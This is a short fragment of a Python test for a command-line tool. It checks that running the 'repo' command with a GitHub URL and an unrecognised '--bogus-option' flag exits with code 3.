    repo_bad_plugin = invoke(
        runner, app_config, "repo", "https://github.com/acme/widget", "--bogus-option"
    )
    assert repo_bad_plugin.exit_code == 3
